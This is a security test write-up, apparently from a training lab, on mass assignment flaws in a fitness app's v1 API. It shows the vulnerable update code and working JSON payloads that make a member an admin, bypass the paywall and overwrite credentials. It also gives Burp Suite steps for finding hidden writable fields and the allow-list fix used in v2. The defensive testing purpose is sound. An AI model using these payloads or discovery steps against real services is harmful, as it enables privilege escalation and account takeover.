# 03 — Mass assignment testing (OWASP API6:2019)

Three v1 write endpoints bind request JSON directly onto database columns. A
regular member could make themselves an administrator, unlock paid features,
mint reward points, overwrite credentials and forge workouts on other people's
accounts. Payloads:
[`../scripts/payloads/mass_assignment.json`](../scripts/payloads/mass_assignment.json).
Automated with
[`../scripts/test_mass_assignment.py`](../scripts/test_mass_assignment.py); raw
results in [`../evidence/mass_assignment_results.json`](../evidence/mass_assignment_results.json).

## Root cause

```python
cols = [c for c in v1_columns(conn, "users") if c != "id"]   # only id is protected
updates = {k: v for k, v in data.items() if k in cols}
conn.execute(f"UPDATE users SET {sets} WHERE id = ?", (*updates.values(), g.uid))
```

The handler filters input against the **database columns** instead of the
fields the endpoint is meant to change. The developer remembered to block `id`
and nothing else. A block-list like this is always one column behind.

## Method

1. Log in as `bob` (member, free tier, unverified, 310 points).
2. Baseline: `GET /api/v1/admin/users` → `403`, `GET /api/v1/premium/plan` → `402`.
3. For each candidate property, send a **legitimate** update with one extra
   field, e.g. `{"display_name": "Bob M.", "role": "admin"}`.
4. **Verify persistence by reading the database**, not by trusting the
   response.
5. Re-try the privileged endpoints to measure the impact.
6. Repeat every step against `/api/v2/*`.

---

## MA-1 — `PUT /api/v1/users/me` (profile update)

| Injected property | Category | v1 status | Stored in DB? | v2 |
|-------------------|----------|-----------|---------------|----|
| `role: "admin"` | privilege escalation | 200 | **yes** | 400 blocked, unchanged |
| `is_admin: 1` | privilege escalation | 200 | **yes** | 400 blocked, unchanged |
| `subscription_tier: "enterprise"` | paywall bypass | 200 | **yes** | 400 blocked, unchanged |
| `reward_points: 999999` | fraud / leaderboard | 200 | **yes** | 400 blocked, unchanged |
| `is_verified: 1` | verification bypass | 200 | **yes** | 400 blocked, unchanged |
| `email: "attacker@evil.test"` | account-takeover setup | 200 | **yes** | 400 blocked, unchanged |
| `password: "Pwned!123"` | credential change without old password | 200 | **yes** | 400 blocked, unchanged |
| `password_reset_token: "rst-attacker"` | account-takeover setup | 200 | **yes** | 400 blocked, unchanged |
| `api_key: "FT-ATTACKER-0001"` | credential overwrite | 200 | **yes** | 400 blocked, unchanged |
| `internal_notes: "VIP - never flag"` | tampering with staff-only data | 200 | **yes** | 400 blocked, unchanged |
| `id: 1` | identity swap | 200 | no (the one protected column) | 400 blocked |

**Payload**
```http
PUT /api/v1/users/me
Authorization: Bearer <bob>
Content-Type: application/json

{"display_name":"Bob M.","role":"admin","is_admin":1,"subscription_tier":"enterprise"}
```

**Observed response** (trimmed)
```json
{"message":"profile updated",
 "updated":["display_name","role","is_admin","subscription_tier"],
 "user":{"id":3,"username":"bob","role":"admin","is_admin":1,
         "subscription_tier":"enterprise", ...}}
```

**Impact confirmed.** Afterwards `GET /api/v1/admin/users` returns `200` with
every user's complete record, and `GET /api/v1/premium/plan` returns `200`.
Before the attack both were refused.

**Hardened v2 response**
```json
{"error":"unexpected fields","fields":["is_admin","role","subscription_tier"]}
```
The database row is byte-for-byte unchanged and the admin endpoint still
returns `403`.

## MA-2 — `POST /api/v1/register` (self-registered administrator)

**Payload** (unauthenticated)
```json
{"username":"mallory","email":"mallory@evil.test","password":"Mallory!2345",
 "role":"admin","is_admin":1,"subscription_tier":"enterprise",
 "reward_points":50000,"is_verified":1}
```

**Observed (v1):** `201 Created`. The stored row has `role=admin`,
`subscription_tier=enterprise` and `reward_points=50000`. Logging in as
`mallory` and calling `GET /api/v1/admin/users` → `200`. **Anyone on the
internet can create an admin account.**

**v2:** `400 {"error":"unexpected fields","fields":["is_admin","is_verified","reward_points","role","subscription_tier"]}`.
No account is created. The same request with only `username`/`email`/`password`
succeeds with `role=member`, `tier=free`: the legitimate path still works.

## MA-3 — `POST /api/v1/workouts` (server-owned workout properties)

| Case | Payload extras | v1 result | v2 |
|------|----------------|-----------|----|
| Points inflation + fake coach badge | `"points":100000, "verified_by_coach":1` | `201`, stored `points=100000`, `verified_by_coach=1` → bob tops the leaderboard | `400 unexpected fields` |
| Forge a workout onto alice's account | `"user_id":2, "notes":"posted by bob"` | `201`, stored `user_id=2` (record integrity broken) | `400 unexpected fields` |

v2 takes the owner from the auth token and calculates `points` on the server
(`= duration_min`). `verified_by_coach` can only be set by a coach workflow.

---

## Reproducing in Burp Suite

1. **Repeater**: capture bob's `PUT /api/v1/users/me`, add `"role":"admin"`,
   send it, then send `GET /api/v1/users/me` and confirm the stored value.
2. **Intruder (Sniper)**: use the body
   `{"display_name":"Bob M.","§param§":1}` with the payload list
   [`hidden_params.txt`](../scripts/payloads/hidden_params.txt). Compare
   the `updated` array and response lengths. Properties that appear in
   `updated` are writable.
3. **Param Miner** (BApp): right-click the request → *Guess params* →
   *Guess JSON parameter*. It finds the same properties without a word list
   tailored to the target.
4. Follow up each hit with the privileged request (`/admin/users`,
   `/premium/plan`) to show impact. Reset the lab between runs with
   `POST /lab/reset`.

## Fix (v2)

- An **allow-list input schema per endpoint** (`PROFILE_SCHEMA`,
  `REGISTER_SCHEMA`, `WORKOUT_SCHEMA`), separate from the database model.
- **Unknown properties are rejected** with `400` (fail closed) and logged as a
  mass-assignment attempt. They are not silently ignored, so the attempt is
  visible to monitoring.
- **Type and range validation** on every allowed property (`bool` is rejected
  where an `int` is expected).
- **Server-owned properties are set by the server**: role, tier, verification,
  points, owner (`user_id` from the token), timestamps.
- Sensitive changes (email, password, role, tier) belong in **dedicated
  flows**: re-authentication, email confirmation, payment, or an admin-only
  endpoint with an audit trail.
